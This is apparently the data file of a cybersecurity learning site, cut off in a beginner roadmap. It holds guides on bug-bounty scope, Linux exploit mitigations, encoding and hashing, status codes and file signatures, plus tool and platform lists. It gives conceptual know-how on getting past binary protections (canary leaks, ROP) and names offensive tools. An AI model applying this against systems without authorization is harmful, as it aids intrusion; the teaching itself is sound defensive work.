  desc: "A practical method for reading a program policy so you never test out of scope, and a checklist to run before every session.",
  objectives: ["Separate in-scope assets, allowed vulnerability classes and prohibited actions", "Interpret wildcard scope correctly", "Keep a record of the policy you tested under"],
  prereqs: ["Basic understanding of what a bug bounty program is"],
  refs: [
    { t: "HackerOne Documentation", u: "https://docs.hackerone.com/", k: "Official documentation" },
    { t: "disclose.io — safe harbor and VDP standards", u: "https://disclose.io/", k: "Standard" },
    { t: "FIRST — CVSS", u: "https://www.first.org/cvss/", k: "Standard" }
  ],
  related: ["access-control-family"],
  body: md`
## Detailed explanation
The scope and policy define the **only** actions the organization has authorized. Testing outside them can be treated as unauthorized access regardless of your intentions. Reading the policy carefully is the most important skill in bounty hunting, and it is also what separates welcome researchers from banned ones.

## How it works
A policy usually has these parts. Extract each one into your notes before touching anything:

1. **In-scope assets**: domains, apps, IP ranges, mobile apps, APIs.
2. **Out-of-scope assets**: often third-party services, marketing sites, corporate IT.
3. **Allowed vulnerability classes** and **excluded classes** (frequently: denial of service, social engineering, physical attacks, missing best-practice headers, self-XSS).
4. **Testing rules**: rate limits, test-account requirements, rules for personal data, no automated scanning, no testing of other users' accounts.
5. **Safe harbor / legal language**: what protection is promised, and under what conditions.
6. **Rewards and severity rules**: how impact is rated, duplicate handling, disclosure terms.

## Common misconceptions
- "If I can reach it, it is in scope." Reachability is not authorization.
- "A wildcard like {{*.example.com}} covers everything the company owns." It covers that domain pattern only, and may still exclude listed subdomains or third-party hosted services.
- "Safe harbor covers anything I do." It usually covers good-faith testing that follows the rules, and nothing else.
- "Silence means permission." Ambiguity means **ask** the program through its official channel and wait.

## Detection methodology
Before each session, run this checklist:

- Is this exact host or app listed, or covered by a wildcard that is not carved out?
- Is the vulnerability class I am about to test allowed?
- Do I need a dedicated test account, and am I only touching my own data?
- Are there rate limits or a ban on automated tools?
- Did the policy change since last time? Save a dated copy (PDF or screenshot) of the policy you tested under.

## Defensive considerations
Organizations: list assets precisely, state excluded classes, document test-account setup and handling of personal data, and publish safe-harbor language. Clear scope reduces noisy reports and legal risk on both sides.

## Authorized lab suggestions
Practise reading real public policies **without testing them**, and extract the six parts above. Then practise the technical side only on intentionally vulnerable labs, such as PortSwigger Academy and OWASP Juice Shop.

## Common mistakes
- Testing an acquired or third-party domain because it "looks related"
- Running scanners where automation is banned
- Accessing other users' data to "prove" impact
- Not keeping the policy version you relied on
`
},
{
  id: "pwn-mitigations",
  title: "Binary Exploit Mitigations: NX, Canaries, ASLR, PIE and RELRO",
  cat: "pwn", sub: "Mitigations", diff: "Intermediate", type: "Guide", origin: "Original",
  date: "2026-12-18", featured: true,
  tags: ["nx", "canary", "aslr", "pie", "relro", "checksec", "elf"],
  desc: "What each Linux binary protection stops, what remains possible, and how to read checksec output before planning anything.",
  objectives: ["Explain what each mitigation prevents", "Read checksec output", "Match a mitigation to the technique class it forces"],
  prereqs: ["Basic C", "Concept of the stack and function return addresses", "Linux command line"],
  refs: [
    { t: "pwntools documentation", u: "https://docs.pwntools.com/", k: "Official documentation" },
    { t: "pwn.college", u: "https://pwn.college/", k: "Learning platform" },
    { t: "GDB documentation", u: "https://sourceware.org/gdb/current/onlinedocs/gdb.html/", k: "Official documentation" }
  ],
  related: [],
  body: md`
## Detailed explanation
Classic stack exploitation overwrites a saved return address and redirects execution to attacker-supplied code. Modern toolchains and kernels add layered protections so that a single memory bug is no longer enough. Knowing which are active tells you which technique classes are even viable.

## How it works
- **NX / DEP (non-executable stack)**: memory pages are writable *or* executable, not both. Injected shellcode on the stack will not run, which pushes exploitation toward **code reuse** (return-to-libc, ROP).
- **Stack canary**: a random value placed between local buffers and the saved return address, checked before the function returns. A linear overflow that corrupts it aborts the program ({{*** stack smashing detected ***}}). It does not stop non-linear writes, and it can be defeated if the value leaks (for example via a format-string bug).
- **ASLR**: the kernel randomizes stack, heap and shared-library base addresses each run. Exploits now need an **information leak** or must avoid depending on absolute addresses.
- **PIE**: randomizes the executable's own load address. Without PIE, the binary's code and PLT sit at fixed addresses even when ASLR is on, so gadgets inside the binary are predictable.
- **RELRO**: *Partial* reorders ELF sections to protect some metadata. *Full* resolves symbols at load time and makes the GOT read-only, which blocks GOT-overwrite techniques.

Check what a binary uses (on your own challenge binary):

~~~bash
checksec --file=./vuln
~~~

~~~python
from pwn import *
elf = ELF("./vuln")   # prints RELRO / Stack / NX / PIE when loaded
~~~

## Common misconceptions
- "ASLR makes exploitation impossible." It makes it dependent on leaks.
- "A canary means no overflow bug." The bug exists; only one exploitation path is blocked.
- "NX stops all code execution." It stops execution of *injected data*, not reuse of existing code.
- "My system's ASLR setting equals the CTF server's." It does not, and library versions differ too.

## Detection methodology
Run {{checksec}} first and write down the result. Then use {{file}} and {{readelf -l}} to confirm the architecture and stack permissions, and GDB (with pwndbg or GEF) to verify behaviour at runtime. Check that your local libc matches the target's if the challenge provides one.

## Defensive considerations
Compile with hardening flags: {{-fstack-protector-strong}}, {{-D_FORTIFY_SOURCE=2}}, {{-fPIE -pie}}, {{-Wl,-z,relro,-z,now}}, {{-Wl,-z,noexecstack}}. Keep ASLR enabled in the kernel. These raise the cost of exploitation but do not replace fixing memory-safety bugs, or using memory-safe languages.

## Authorized lab suggestions
The pwn.college modules on memory errors and exploit mitigations, and your own small C programs compiled with and without each flag inside a VM.

## Common mistakes
- Skipping {{checksec}} and guessing
- Debugging with ASLR disabled and forgetting it is enabled remotely
- Mixing 32-bit and 64-bit assumptions
- Using the wrong libc for offsets
`
},
{
  id: "crypto-encoding-hashing",
  title: "Encoding vs Encryption vs Hashing",
  cat: "crypto", sub: "Encoding & Hashing", diff: "Beginner", type: "Guide", origin: "Original",
  date: "2026-12-18",
  tags: ["base64", "hash", "hmac", "encryption", "password-hashing"],
  desc: "Three things beginners confuse constantly: what each one is for, how to recognize them in a CTF, and what to use in real systems.",
  objectives: ["Distinguish reversible encoding, keyed encryption and one-way hashing", "Explain why password storage needs slow salted hashing", "Use a systematic approach to identify unknown encoded data"],
  prereqs: ["Basic Python"],
  refs: [
    { t: "CryptoHack", u: "https://cryptohack.org/", k: "Learning platform" },
    { t: "OWASP Password Storage Cheat Sheet", u: "https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html", k: "Official documentation" },
    { t: "OWASP Cryptographic Storage Cheat Sheet", u: "https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html", k: "Official documentation" },
    { t: "The Matasano / Cryptopals challenges", u: "https://cryptopals.com/", k: "Learning platform" }
  ],
  related: [],
  body: md`
## Detailed explanation
- **Encoding** changes the *representation* of data (Base64, hex, URL-encoding). It uses no secret and is meant to be reversed by anyone. It provides **no security**.
- **Encryption** transforms data with a **key** so only holders of the key can recover it. Purpose: confidentiality.
- **Hashing** maps input of any size to a fixed-size digest and is designed to be **one-way**. Purpose: integrity checks, fingerprints, and (with extra care) password storage. A hash is not encryption: there is nothing to "decrypt".
- A **MAC / HMAC** is a keyed hash: it proves both integrity and that the sender knew the key.

## How it works
~~~python
import base64, hashlib, hmac
print(base64.b64encode(b"hello"))                    # encoding: reversible, no secret
print(hashlib.sha256(b"hello").hexdigest())          # hash: one-way, fixed length
print(hmac.new(b"key", b"hello", "sha256").hexdigest())  # HMAC: needs the key
~~~

Why password storage is special: attackers who steal a database can test billions of guesses per second against a fast hash. Use a **slow, salted, memory-hard or work-factor** function (Argon2id, scrypt, bcrypt or PBKDF2) so each guess is expensive and identical passwords do not produce identical hashes. MD5 and SHA-1 have known collision attacks and should not be used where collision resistance matters.

## Common misconceptions
- "Base64 hides data." It is a reversible alphabet change.
- "Hashing is encryption." There is no key and no decryption; recovery is by guessing inputs.
- "A salted hash cannot be cracked." Salting defeats precomputed tables; weak passwords are still guessable.
- "SHA-256 is fine for passwords." It is a good general hash but too fast for password storage.

## Detection methodology
Identify unknown data systematically, treating every guess as a **hypothesis**:

1. Character set: only {{0-9a-f}} suggests hex; {{A-Za-z0-9+/}} with trailing {{=}} suggests Base64.
2. Length: 32 hex characters is *consistent with* an MD5-sized digest, 64 with SHA-256, but length alone proves nothing.
3. Try decoding and check whether the result is readable text or a recognizable file header (see [[cs-file-signatures]]).
4. Expect **layers**: Base64 of hex of compressed data is common in CTFs.

## Defensive considerations
Never invent your own cipher. Use vetted libraries and authenticated encryption (AES-GCM or ChaCha20-Poly1305). Compare MACs in constant time ({{hmac.compare_digest}}). Manage keys outside source code.

## Authorized lab suggestions
CryptoHack's introductory courses and picoCTF's cryptography challenges are designed for exactly this.

## Common mistakes
- Treating hash length as certainty
- Forgetting a trailing newline when hashing ({{echo}} adds one; {{echo -n}} does not)
- Comparing digests with {{==}} in security code
- Stopping after one decode layer
`
},
{
  id: "cs-http-status",
  title: "HTTP Status Codes Cheatsheet",
  cat: "web", sub: "Web Fundamentals", diff: "Beginner", type: "Cheatsheet", origin: "Educational example",
  date: "2026-12-18",
  tags: ["http", "status-codes", "reference"],
  desc: "The status codes you meet most often, with the security-relevant behaviour of each.",
  refs: [
    { t: "MDN — HTTP response status codes", u: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Status", k: "Official documentation" },
    { t: "RFC 9110 — Status Codes", u: "https://www.rfc-editor.org/rfc/rfc9110", k: "Standard" }
  ],
  related: ["http-fundamentals"],
  body: md`
## Codes (copyable)
~~~text
200 OK                      Request succeeded
201 Created                 Resource created (check Location header)
204 No Content              Success, no body
301 Moved Permanently       Permanent redirect
302 Found                   Temporary redirect (method may change)
303 See Other               Redirect to GET
304 Not Modified            Cached copy still valid
307 Temporary Redirect      Redirect, method preserved
308 Permanent Redirect      Redirect, method preserved
400 Bad Request             Malformed request
401 Unauthorized            Not authenticated (needs credentials)
403 Forbidden               Authenticated but not allowed
404 Not Found               Missing (or hidden on purpose)
405 Method Not Allowed      Method unsupported on this path
409 Conflict                State conflict (duplicate, version)
413 Content Too Large       Body exceeds limit
415 Unsupported Media Type  Content-Type not accepted
422 Unprocessable Content   Syntactically valid, semantically invalid
429 Too Many Requests       Rate limited (check Retry-After)
500 Internal Server Error   Unhandled server fault
501 Not Implemented         Method not supported by server
502 Bad Gateway             Upstream returned invalid response
503 Service Unavailable     Overloaded or down
504 Gateway Timeout         Upstream did not answer in time
~~~

## Security notes
- **401 vs 403**: 401 means "who are you?", 403 means "I know you, and no". Inconsistent use can leak whether a resource exists.
- **404 vs 403 differences** can enable object enumeration. Return the same response for "does not exist" and "not yours" when hiding existence matters.
- **3xx** responses driven by user input are where open redirects live.
- **429** shows a rate limit exists; test whether it is per IP, per account or per endpoint (only where authorized).
- **5xx** with stack traces is information disclosure; production should show generic errors.
`
},
{
  id: "cs-file-signatures",
  title: "Common File Signatures (Magic Bytes)",
  cat: "forensics", sub: "Disk & File Systems", diff: "Beginner", type: "Cheatsheet", origin: "Educational example",
  date: "2026-12-18",
  tags: ["magic-bytes", "file-signatures", "carving", "xxd", "file"],
  desc: "Header bytes for frequent formats, plus how to check them, for identifying disguised or damaged files.",
  refs: [
    { t: "Gary Kessler's File Signatures Table", u: "https://www.garykessler.net/library/file_sigs.html", k: "External reference" }
  ],
  related: ["crypto-encoding-hashing"],
  body: md`
## Signatures (copyable)
~~~text
Format        Hex bytes (start of file)    ASCII hint
PNG           89 50 4E 47 0D 0A 1A 0A      .PNG....
JPEG          FF D8 FF                     ...
GIF           47 49 46 38 37|39 61         GIF87a / GIF89a
PDF           25 50 44 46                  %PDF
ZIP           50 4B 03 04                  PK..   (also docx/xlsx/apk/jar)
GZIP          1F 8B                        ..
7-Zip         37 7A BC AF 27 1C            7z....
RAR           52 61 72 21 1A 07            Rar!..
ELF           7F 45 4C 46                  .ELF
PE / EXE      4D 5A                        MZ
Java class    CA FE BA BE                  ....
SQLite        53 51 4C 69 74 65 20 66 6F 72   SQLite for(mat 3)
~~~

## Checking a file
~~~bash
file mystery.bin          # identify by signature
xxd mystery.bin | head    # view the first bytes
binwalk mystery.bin       # look for embedded files
~~~

## Notes
- A signature is a **strong hint, not proof**. Attackers and puzzle authors craft *polyglots* and files with fake headers.
- OOXML documents, APKs and JARs are ZIP containers; list them with {{unzip -l}}.
- A wrong or missing header in a CTF often means the header was **deliberately damaged**. Compare against the table and repair the first bytes.
- Trailing data after a format's end marker can hide extra content; check it in a hex editor.
`
},
{
  id: "tpl-writeup",
  title: "CTF Writeup Template",
  cat: "misc", sub: "Methodology", diff: "Beginner", type: "Template", origin: "Original",
  date: "2025-03-10",
  tags: ["writeup", "template", "documentation", "methodology"],
  desc: "A reusable structure for team writeups that teaches the method, not just the flag. Copy it and fill it in.",
  objectives: ["Write a writeup others can learn from", "Separate observations from conclusions", "Avoid leaking active challenge solutions"],
  prereqs: ["A solved challenge you may legitimately publish"],
  related: ["bounty-read-scope"],
  body: md`
## Detailed explanation
A good writeup records the *reasoning*, including dead ends, so a reader can reproduce the thinking on a different challenge. Only record real events: never invent results, rankings or competitions.

## Template (copyable)
~~~text
# <Challenge name>

Event: <CTF name and year> (real events only)
Category: <web | pwn | reverse | crypto | forensics | osint | misc>
Difficulty: <as rated by the organizers, or your estimate (say which)>
Points/Solves: <if known>
Author(s): <team member handles>
Date: <YYYY-MM-DD>
Provenance: <Original team content | Educational example>

## Summary
Two or three sentences: what the challenge is, the bug or idea, and the result.

## Challenge description
Quote or paraphrase the prompt and list the files or services provided.

## Initial analysis
What you observed first. Tools used and exact commands.

## Dead ends
What you tried that did not work and why. This is the most valuable part.

## Technical analysis
The underlying vulnerability or concept, explained so a newcomer can follow.

## Solution
Step-by-step reproduction with commands or code.

## Flag / proof
<redact the flag if the challenge is still live>

## Lessons learned
What generalizes to other challenges. Mitigations if this were a real system.

## References
Official documentation and sources only. Mark any you could not verify as UNVERIFIED.
~~~

## Publishing rules
- Publish only after the event's rules allow it, and never share solutions to a running competition.
- Do not include another team's work without permission and credit.
- Do not publish real personal data discovered during OSINT or forensics challenges.
`
}
];

const T = (name, cat, diff, d, p, site, docs, gh, rel) => ({
  id: "tool-" + name.toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/^-|-$/g, ""),
  name, cat, diff, d, p, site, docs: docs || "", gh: gh || "", rel: rel || []
});

const TOOLS = [
  T("Burp Suite", "Web Security", "Intermediate", "Intercepting proxy and web testing toolkit.", "Inspect, modify and replay HTTP(S) traffic.", "https://portswigger.net/burp", "https://portswigger.net/burp/documentation", "", ["http-fundamentals", "access-control-family"]),
  T("OWASP ZAP", "Web Security", "Beginner", "Open-source web application security scanner and proxy.", "Passive/active scanning and manual testing.", "https://www.zaproxy.org/", "https://www.zaproxy.org/docs/", "https://github.com/zaproxy/zaproxy"),
  T("Caido", "Web Security", "Intermediate", "Lightweight web security auditing proxy.", "Intercept and replay requests.", "https://caido.io/", "https://docs.caido.io/", "https://github.com/caido/caido"),
  T("Postman", "Web Security", "Beginner", "API client and testing platform.", "Build and send API requests.", "https://www.postman.com/", "https://learning.postman.com/docs/"),
  T("Insomnia", "Web Security", "Beginner", "API client for REST and GraphQL.", "Craft and organize API requests.", "https://insomnia.rest/", "https://docs.insomnia.rest/", "https://github.com/Kong/insomnia"),
  T("ffuf", "Web Security", "Intermediate", "Fast web fuzzer written in Go.", "Content discovery and parameter fuzzing (authorized targets, rate-limited).", "https://github.com/ffuf/ffuf", "", "https://github.com/ffuf/ffuf"),
  T("httpx", "Web Security", "Beginner", "HTTP probing toolkit from ProjectDiscovery.", "Check which hosts are alive and fingerprint them.", "https://github.com/projectdiscovery/httpx", "https://docs.projectdiscovery.io/", "https://github.com/projectdiscovery/httpx"),
  T("nuclei", "Web Security", "Intermediate", "Template-based vulnerability scanner.", "Run community or custom checks against in-scope targets.", "https://github.com/projectdiscovery/nuclei", "https://docs.projectdiscovery.io/", "https://github.com/projectdiscovery/nuclei"),
  T("katana", "Web Security", "Intermediate", "Web crawling framework.", "Crawl sites to enumerate endpoints.", "https://github.com/projectdiscovery/katana", "https://docs.projectdiscovery.io/", "https://github.com/projectdiscovery/katana"),
  T("gau", "Web Security", "Beginner", "Fetches known URLs from public archives.", "Historical URL discovery.", "https://github.com/lc/gau", "", "https://github.com/lc/gau"),
  T("waybackurls", "Web Security", "Beginner", "Lists URLs the Wayback Machine knows for a domain.", "Historical endpoint discovery.", "https://github.com/tomnomnom/waybackurls", "", "https://github.com/tomnomnom/waybackurls"),
  T("Subfinder", "Web Security", "Beginner", "Passive subdomain discovery.", "Enumerate subdomains from public sources.", "https://github.com/projectdiscovery/subfinder", "https://docs.projectdiscovery.io/", "https://github.com/projectdiscovery/subfinder"),
  T("Amass", "Web Security", "Intermediate", "OWASP attack-surface mapping and asset discovery.", "Subdomain and infrastructure enumeration.", "https://owasp.org/www-project-amass/", "", "https://github.com/owasp-amass/amass"),
  T("dnsx", "Web Security", "Beginner", "Fast DNS toolkit.", "Resolve and query many DNS records.", "https://github.com/projectdiscovery/dnsx", "https://docs.projectdiscovery.io/", "https://github.com/projectdiscovery/dnsx"),
  T("WhatWeb", "Web Security", "Beginner", "Website technology fingerprinting.", "Identify CMS, frameworks and server software.", "https://morningstarsecurity.com/research/whatweb", ""),
  T("Nmap", "Network", "Beginner", "The standard network scanner.", "Host discovery, port and service scanning.", "https://nmap.org/", "https://nmap.org/book/man.html", "https://github.com/nmap/nmap"),
  T("Wireshark", "Network", "Beginner", "Network protocol analyzer.", "Capture and inspect packets.", "https://www.wireshark.org/", "https://www.wireshark.org/docs/"),
  T("tcpdump", "Network", "Intermediate", "Command-line packet capture.", "Capture traffic on a host.", "https://www.tcpdump.org/", "https://www.tcpdump.org/manpages/tcpdump.1.html", "https://github.com/the-tcpdump-group/tcpdump"),
  T("Ncat (Netcat)", "Network", "Beginner", "Nmap project's netcat implementation.", "Read/write network connections, simple listeners.", "https://nmap.org/ncat/", ""),
  T("Masscan", "Network", "Advanced", "Very fast Internet-scale port scanner.", "Large-range port discovery (can be disruptive; authorized ranges only).", "https://github.com/robertdavidgraham/masscan", "", "https://github.com/robertdavidgraham/masscan"),
  T("OpenSSL", "Network", "Intermediate", "TLS toolkit and crypto library with CLI.", "Inspect certificates, test TLS, hash and encrypt.", "https://www.openssl.org/", "https://docs.openssl.org/", "https://github.com/openssl/openssl"),
  T("GDB", "PWN", "Intermediate", "GNU debugger.", "Run, inspect and control native programs.", "https://www.sourceware.org/gdb/", "https://sourceware.org/gdb/current/onlinedocs/gdb.html/"),
  T("pwndbg", "PWN", "Intermediate", "GDB plugin for exploit development.", "Better memory, register and heap views.", "https://pwndbg.re/", "", "https://github.com/pwndbg/pwndbg"),
  T("GEF", "PWN", "Intermediate", "GDB Enhanced Features plugin.", "Exploit-development helpers in GDB.", "https://github.com/hugsy/gef", "https://hugsy.github.io/gef/", "https://github.com/hugsy/gef"),
  T("checksec", "PWN", "Beginner", "Reports binary hardening features.", "See NX, PIE, canary and RELRO status.", "https://github.com/slimm609/checksec.sh", "", "https://github.com/slimm609/checksec.sh", ["pwn-mitigations"]),
  T("pwntools", "PWN", "Intermediate", "Python CTF and exploit-development library.", "Process interaction, packing, ELF handling.", "https://docs.pwntools.com/", "https://docs.pwntools.com/", "https://github.com/Gallopsled/pwntools", ["pwn-mitigations"]),
  T("ROPgadget", "PWN", "Advanced", "Searches binaries for ROP gadgets.", "Find usable gadgets for code-reuse chains.", "https://github.com/JonathanSalwan/ROPgadget", "", "https://github.com/JonathanSalwan/ROPgadget"),
  T("Ghidra", "Reverse Engineering", "Intermediate", "NSA open-source reverse engineering suite.", "Disassembly and decompilation.", "https://ghidra-sre.org/", "", "https://github.com/NationalSecurityAgency/ghidra"),
  T("IDA Free", "Reverse Engineering", "Intermediate", "Free edition of the IDA disassembler.", "Interactive disassembly.", "https://hex-rays.com/ida-free", "https://docs.hex-rays.com/"),
  T("Radare2", "Reverse Engineering", "Advanced", "Command-line reverse engineering framework.", "Scriptable disassembly and debugging.", "https://rada.re/n/", "https://book.rada.re/", "https://github.com/radareorg/radare2"),
  T("Cutter", "Reverse Engineering", "Intermediate", "GUI for the Rizin framework.", "Friendly disassembler and decompiler front-end.", "https://cutter.re/", "", "https://github.com/rizinorg/cutter"),
  T("Binary Ninja", "Reverse Engineering", "Intermediate", "Commercial reverse engineering platform (free tier available — check site).", "Disassembly, IL and decompilation.", "https://binary.ninja/", "https://docs.binary.ninja/"),
  T("CyberChef", "Cryptography", "Beginner", "GCHQ's browser 'cyber Swiss army knife'.", "Chain encodings, hashes, ciphers and transforms.", "https://gchq.github.io/CyberChef/", "", "https://github.com/gchq/CyberChef", ["crypto-encoding-hashing"]),
  T("SageMath", "Cryptography", "Advanced", "Open-source mathematics system.", "Number theory and cryptanalysis scripting.", "https://www.sagemath.org/", "https://doc.sagemath.org/", "https://github.com/sagemath/sage"),
  T("RsaCtfTool", "Cryptography", "Intermediate", "Automates common RSA attacks on weak keys.", "Recover keys for CTF RSA challenges.", "https://github.com/RsaCtfTool/RsaCtfTool", "", "https://github.com/RsaCtfTool/RsaCtfTool"),
  T("Autopsy", "Forensics", "Beginner", "GUI digital forensics platform.", "Analyze disk images.", "https://www.autopsy.com/", "", "https://github.com/sleuthkit/autopsy"),
  T("Volatility 3", "Forensics", "Advanced", "Memory forensics framework.", "Analyze RAM dumps.", "https://volatilityfoundation.org/", "https://volatility3.readthedocs.io/", "https://github.com/volatilityfoundation/volatility3"),
  T("Binwalk", "Forensics", "Beginner", "Firmware and file analysis tool.", "Find and extract embedded files.", "https://github.com/ReFirmLabs/binwalk", "", "https://github.com/ReFirmLabs/binwalk", ["cs-file-signatures"]),
  T("ExifTool", "Forensics", "Beginner", "Reads and writes file metadata.", "Inspect EXIF and other metadata.", "https://exiftool.org/", "", "https://github.com/exiftool/exiftool"),
  T("Foremost", "Forensics", "Beginner", "File carving tool.", "Recover files by headers and footers.", "https://foremost.sourceforge.net/", "", "", ["cs-file-signatures"]),
  T("The Sleuth Kit", "Forensics", "Intermediate", "Command-line disk forensics library.", "File system and timeline analysis.", "https://www.sleuthkit.org/", "", "https://github.com/sleuthkit/sleuthkit"),
  T("theHarvester", "OSINT", "Beginner", "Gathers emails, names and subdomains from public sources.", "Passive reconnaissance.", "https://github.com/laramies/theHarvester", "", "https://github.com/laramies/theHarvester"),
  T("Sherlock", "OSINT", "Beginner", "Searches usernames across social platforms.", "Username investigation (lawful, privacy-respecting use only).", "https://sherlockproject.xyz/", "", "https://github.com/sherlock-project/sherlock"),
  T("Maltego", "OSINT", "Intermediate", "Link-analysis and investigation platform.", "Visualize relationships between entities.", "https://www.maltego.com/", "https://docs.maltego.com/"),
  T("SpiderFoot", "OSINT", "Intermediate", "Automated OSINT collection.", "Aggregate public data about a target you may research.", "https://www.spiderfoot.net/", "", "https://github.com/smicallef/spiderfoot"),
  T("Shodan", "OSINT", "Beginner", "Search engine for Internet-connected devices.", "Infrastructure intelligence.", "https://www.shodan.io/", "https://help.shodan.io/"),
  T("Censys", "OSINT", "Intermediate", "Internet-wide scan data and search.", "Host and certificate intelligence.", "https://censys.com/", "https://docs.censys.com/"),
  T("Python", "Development", "Beginner", "General-purpose language used for most CTF scripting.", "Automation, exploit scripts, crypto.", "https://www.python.org/", "https://docs.python.org/3/", "https://github.com/python/cpython"),
  T("Git", "Development", "Beginner", "Distributed version control.", "Track and share code and notes.", "https://git-scm.com/", "https://git-scm.com/doc"),
  T("Docker", "Development", "Intermediate", "Container platform.", "Run vulnerable labs and tools in isolation.", "https://www.docker.com/", "https://docs.docker.com/"),
  T("VS Code", "Development", "Beginner", "Source-code editor.", "Write scripts and notes.", "https://code.visualstudio.com/", "https://code.visualstudio.com/docs", "https://github.com/microsoft/vscode"),
  T("Jupyter", "Development", "Beginner", "Interactive notebooks.", "Experiment with crypto and data analysis.", "https://jupyter.org/", "https://docs.jupyter.org/", "https://github.com/jupyter/notebook")
];

const P = (o, name, cats, beg, cost, url, d) => ({
  id: "plat-" + name.toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/^-|-$/g, ""),
  o, name, cats, beg, cost, url, d
});
const PAID = "Free and paid options — pricing not verified here, check the site";

const PLATFORMS = [
  P(1, "OverTheWire", "Linux, networking, wargames", "Yes (Bandit)", "Free", "https://overthewire.org/", "Wargames that teach command-line and security basics; Bandit is the classic start."),
  P(2, "picoCTF", "Mixed CTF", "Yes", "Free", "https://picoctf.org/", "Beginner-oriented CTF from Carnegie Mellon, with an always-available practice gym."),
  P(3, "TryHackMe", "Guided rooms: web, network, Linux", "Yes", PAID, "https://tryhackme.com/", "Guided, browser-based learning rooms with structured paths."),
  P(4, "PortSwigger Web Security Academy", "Web security", "Yes", "Free (account required)", "https://portswigger.net/web-security", "The strongest free structured web security course with hands-on labs, by the makers of Burp Suite."),
  P(5, "Damn Vulnerable Web Application (DVWA)", "Web, self-hosted", "Yes", "Free, self-hosted", "https://github.com/digininja/DVWA", "Intentionally vulnerable PHP/MySQL app with adjustable difficulty. Run it only locally, never exposed."),
  P(6, "OWASP Juice Shop", "Web, self-hosted", "Yes", "Free, self-hosted", "https://owasp.org/www-project-juice-shop/", "Modern intentionally insecure web app covering the OWASP Top 10 with a scoreboard."),
  P(7, "WebGoat", "Web, self-hosted", "Yes", "Free, self-hosted", "https://owasp.org/www-project-webgoat/", "OWASP's deliberately insecure Java app with guided lessons."),
  P(8, "CryptoHack", "Cryptography", "Yes", "Free", "https://cryptohack.org/", "Interactive cryptography challenges and courses (this is the same site as 'Cryptohack.org' in your list; merged to avoid a duplicate)."),
  P(9, "pwn.college", "PWN, systems, reverse engineering", "Yes, but demanding", "Free", "https://pwn.college/", "ASU's structured dojo for binary exploitation and systems security."),
  P(10, "PentesterLab", "Web, code review", "Yes", PAID, "https://pentesterlab.com/", "Exercises and learning paths focused on web vulnerabilities."),
  P(11, "Root-Me", "Mixed: web, crypto, forensics, reversing", "Partly", "Largely free — check the site", "https://www.root-me.org/", "Large challenge platform with many categories and a community."),
  P(12, "CTFlearn", "Mixed CTF", "Yes", "Check the site", "https://ctflearn.com/", "Community-driven beginner CTF challenge site."),
  P(13, "Hack The Box Academy", "Structured modules: web, network, AD", "Yes", PAID, "https://referral.hackthebox.com/mzX9uJ6", "Module-based training from Hack The Box; tiered access."),
  P(14, "CyberDefenders", "Blue team, DFIR", "Partly", PAID, "https://cyberdefenders.org/", "Defensive challenges: forensics, threat hunting and SOC scenarios."),
  P(15, "Blue Team Labs Online", "Blue team, DFIR", "Partly", PAID, "https://blueteamlabs.online/", "Defensive investigation labs and challenges."),
  P(16, "Malware-Traffic-Analysis.net", "Network forensics, PCAP", "Partly", "Free", "https://www.malware-traffic-analysis.net/", "Packet captures and exercises for analysing malicious traffic. Handle samples in an isolated VM."),
  P(17, "CTFtime", "CTF calendar and team ratings", "Yes (for finding events)", "Free", "https://ctftime.org/", "The aggregator for CTF events, writeups and team results. Use it once you are ready to compete.")
];

const ROADMAPS = [
  {
    id: "rm-beginner", title: "Beginner Cybersecurity Roadmap",
    summary: "From zero knowledge to a working cybersecurity foundation — understand the technology before attacking or defending it, then prove each skill with a practical lab instead of a certificate. This version is built so a complete beginner can go from Beginner to Intermediate using resources that are almost entirely free.",
    prereq: ["Basic computer use (install software, manage files and folders)", "Willingness to read documentation and troubleshoot problems", "A computer with 8GB+ RAM (16GB recommended) and 40–60GB free space — no expensive hardware needed"],
    res: ["http-fundamentals", "crypto-encoding-hashing", "cs-http-status", "tpl-writeup"],
    budget: {
      note: "The whole roadmap can be completed for ৳0. The only optional spend is a TryHackMe Premium month if you want every guided room instead of just the free ones — everything required to hit each milestone below has a free path.",
      total: "Optional spend: ~৳0–1,500 total (TryHackMe Premium ≈ ৳1,200–1,500 for one month, entirely optional)"
    },
    stages: [
      {
        lvl: "Part 1 — Beginner Foundations: How Computers & Networks Work",
        topics: [
          "Computer fundamentals: hardware vs software, binary/hex, files, processes, virtualization",
          "Operating system basics: kernel vs user space, users/groups, permissions, services, logs",
          "Linux command line: navigation, file management, grep/find, pipes & redirection, SSH",
          "Networking fundamentals: IP, DNS, TCP/UDP, OSI/TCP-IP model, ports, NAT, DHCP",
          "Internet & web fundamentals: URLs, HTTP request/response, status codes, HTTPS basics",
          "Basic Python scripting: variables, loops, functions, file I/O, JSON, exceptions",
          "Intro to cybersecurity: CIA triad, authN vs authZ, threats/vulnerabilities/risks, MFA, phishing"
        ],
        goals: [
          "Install a Linux VM and take/restore a snapshot independently",
          "Navigate the filesystem, manage files and permissions without a GUI",
          "Explain DNS resolution, the TCP three-way handshake, and TCP vs UDP",
          "Trace what happens between entering a URL and the page rendering",
          "Write 3+ independent Python scripts (file parsing, JSON, basic automation)",
          "Explain the CIA triad and configure MFA on a real account"
        ],
        labs: [
          "VirtualBox + Ubuntu VM setup, with a snapshot/restore test",
          "OverTheWire Bandit, levels 0–15",
          "TryHackMe — Pre Security path (free rooms)",
          "Inspect a real HTTP request/response in browser DevTools, then repeat it with curl"
        ],
        resources: [
          { name: "VirtualBox", url: "https://www.virtualbox.org/", cost: "Free", note: "Virtualization — run Linux without repartitioning your drive" },
          { name: "Ubuntu Desktop", url: "https://ubuntu.com/download/desktop", cost: "Free", note: "Linux distro for the VM" },
          { name: "OverTheWire — Bandit", url: "https://overthewire.org/wargames/bandit/", cost: "Free", note: "Linux command-line & SSH wargame" },
          { name: "TryHackMe — Pre Security", url: "https://tryhackme.com/path/outline/presecurity", cost: "Free rooms · Premium optional (~৳1,200–1,500/mo)", note: "Guided computer, network and web fundamentals" },
          { name: "Cisco Networking Academy", url: "https://www.netacad.com/", cost: "Free", note: "Structured networking course" },
          { name: "MDN Web Docs", url: "https://developer.mozilla.org/en-US/docs/Web", cost: "Free", note: "How the Web Works, HTTP overview" },
          { name: "Python — Official Tutorial", url: "https://docs.python.org/3/tutorial/", cost: "Free", note: "Core language reference" },
